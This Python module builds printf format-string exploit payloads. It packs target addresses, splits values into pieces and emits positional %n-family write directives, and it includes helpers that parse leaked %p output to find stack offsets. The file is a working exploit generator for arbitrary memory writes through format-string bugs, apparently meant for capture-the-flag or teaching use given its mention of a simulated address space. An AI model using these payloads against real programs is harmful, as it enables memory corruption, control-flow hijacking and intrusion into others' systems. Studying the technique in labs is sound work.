"""Payload planning for classic printf format-string writes.

The planner packs target addresses into stack pointer slots, splits each
value into fixed-size pieces, sorts the pieces by value so the printed byte
counter only grows, and emits positional ``%n`` family writes.
"""

from __future__ import annotations

from dataclasses import dataclass

SUPPORTED_ARCHS = (32, 64)
SUPPORTED_PIECES = (1, 2, 4)
SUPPORTED_WIDTHS = (1, 2, 4, 8)

_MODIFIERS = {1: "hhn", 2: "hn", 4: "n"}
_SPECIFIER_NAMES = {1: "%hhn", 2: "%hn", 4: "%n"}


class EngineError(ValueError):
    """Raised when a payload request cannot be built."""


@dataclass(frozen=True)
class WriteSpec:
    """A value to write at an absolute address in the simulated address space."""

    address: int
    value: int
    width: int = 4


@dataclass(frozen=True)
class Chunk:
    """One ``%n``-family write to a piece-sized slice of a target."""

    address: int
    value: int
    piece: int
    write_index: int


@dataclass(frozen=True)
class FormatPlan:
    """The generated payload and the metadata needed to simulate it."""

    arch: int
    offset: int
    piece: int
    pointer_size: int
    chunks: tuple[Chunk, ...]
    format_string: str
    payload: bytes

    @property
    def specifier(self) -> str:
        """Return the printf conversion used for each chunk."""

        return _SPECIFIER_NAMES[self.piece]


def _as_int(value: object, name: str) -> int:
    if isinstance(value, bool) or not isinstance(value, int):
        raise EngineError(f"{name} must be an integer")
    return value


def pointer_size(arch: int) -> int:
    """Return the pointer size in bytes for a supported architecture."""

    if arch not in SUPPORTED_ARCHS:
        raise EngineError(f"unsupported architecture: {arch!r} (use 32 or 64)")
    return arch // 8


def validate_writes(writes: list[WriteSpec] | tuple[WriteSpec, ...]) -> None:
    """Validate writes and reject overlapping target ranges."""

    if not writes:
        raise EngineError("at least one --write is required")

    intervals: list[tuple[int, int]] = []
    for write in writes:
        address = _as_int(write.address, "address")
        value = _as_int(write.value, "value")
        width = _as_int(write.width, "width")
        if width not in SUPPORTED_WIDTHS:
            raise EngineError(f"width must be one of {SUPPORTED_WIDTHS}, got {width}")
        if address < 0:
            raise EngineError(f"address must not be negative: {address}")
        if value < 0:
            raise EngineError(f"value must not be negative: {value}")
        limit = 1 << (8 * width)
        if value >= limit:
            raise EngineError(f"value 0x{value:x} does not fit in {width} byte(s)")
        intervals.append((address, address + width))

    intervals.sort()
    for index in range(1, len(intervals)):
        prev_start, prev_end = intervals[index - 1]
        start, _end = intervals[index]
        if start < prev_end:
            raise EngineError(
                f"overlapping writes: [0x{prev_start:x}, 0x{prev_end:x}) and "
                f"starting at 0x{start:x}"
            )


def build_plan(
    writes: list[WriteSpec] | tuple[WriteSpec, ...],
    *,
    offset: int,
    arch: int = 64,
    piece: int = 2,
    max_count: int | None = None,
) -> FormatPlan:
    """Build a format-string payload for the requested writes."""

    offset = _as_int(offset, "offset")
    if offset < 1:
        raise EngineError("offset must be at least 1")
    ptr_size = pointer_size(arch)
    if piece not in SUPPORTED_PIECES:
        raise EngineError(f"piece must be one of {SUPPORTED_PIECES}, got {piece}")
    if max_count is not None:
        max_count = _as_int(max_count, "max_count")
        if max_count < 1:
            raise EngineError("max_count must be at least 1")
    validate_writes(writes)

    max_address = 1 << arch
    chunks: list[Chunk] = []
    for write_index, write in enumerate(writes):
        if write.width % piece != 0:
            raise EngineError(f"width {write.width} is not a multiple of piece size {piece}")
        if write.address + write.width > max_address:
            raise EngineError(f"write at 0x{write.address:x} exceeds the {arch}-bit address space")
        pieces = write.width // piece
        mask = (1 << (8 * piece)) - 1
        for piece_index in range(pieces):
            chunks.append(
                Chunk(
                    address=write.address + piece_index * piece,
                    value=(write.value >> (8 * piece * piece_index)) & mask,
                    piece=piece,
                    write_index=write_index,
                )
            )

    chunks.sort(key=lambda chunk: (chunk.value, chunk.address, chunk.write_index))
    printed_total = chunks[-1].value if chunks else 0
    if max_count is not None and printed_total > max_count:
        raise EngineError(
            f"plan would print {printed_total} bytes, above max_count {max_count}; "
            "use a smaller --piece or raise --max-count"
        )

    address_table = b"".join(chunk.address.to_bytes(ptr_size, "little") for chunk in chunks)
    directives: list[str] = []
    printed = 0
    modifier = _MODIFIERS[piece]
    for position, chunk in enumerate(chunks):
        if chunk.value > printed:
            directives.append(f"%{chunk.value - printed}c")
            printed = chunk.value
        argument_index = offset + position
        directives.append(f"%{argument_index}${modifier}")

    format_string = "".join(directives)
    payload = address_table + format_string.encode("ascii")
    return FormatPlan(
        arch=arch,
        offset=offset,
        piece=piece,
        pointer_size=ptr_size,
        chunks=tuple(chunks),
        format_string=format_string,
        payload=payload,
    )


def parse_leak(text: str) -> list[int | None]:
    """Split leaked ``%p`` output into integer slots, keeping positions stable."""

    tokens: list[int | None] = []
    for raw in text.split():
        token = raw.strip(",;[]")
        if token in {"", "(nil)", "nil", "(0x0)", "0x0"}:
            tokens.append(None)
            continue
        try:
            tokens.append(int(token, 0))
        except ValueError:
            tokens.append(None)
    return tokens


def find_offsets(tokens: list[int | None], marker: int, *, arch: int = 64) -> list[int]:
    """Return the 1-based argument offsets whose leaked value matches ``marker``."""

    if arch not in (32, 64):
        raise EngineError(f"arch must be 32 or 64, got {arch}")
    mask = (1 << arch) - 1
    wanted = marker & mask
    matches = [
        index
        for index, value in enumerate(tokens, start=1)
        if value is not None and value & mask == wanted
    ]
    if arch == 32 and marker > 0xFFFFFFFF:
        for index in range(len(tokens) - 1):
            low, high = tokens[index], tokens[index + 1]
            if low is None or high is None:
                continue
            combined = ((high & 0xFFFFFFFF) << 32) | (low & 0xFFFFFFFF)
            if combined == marker and index + 1 not in matches:
                matches.append(index + 1)
    return sorted(matches)
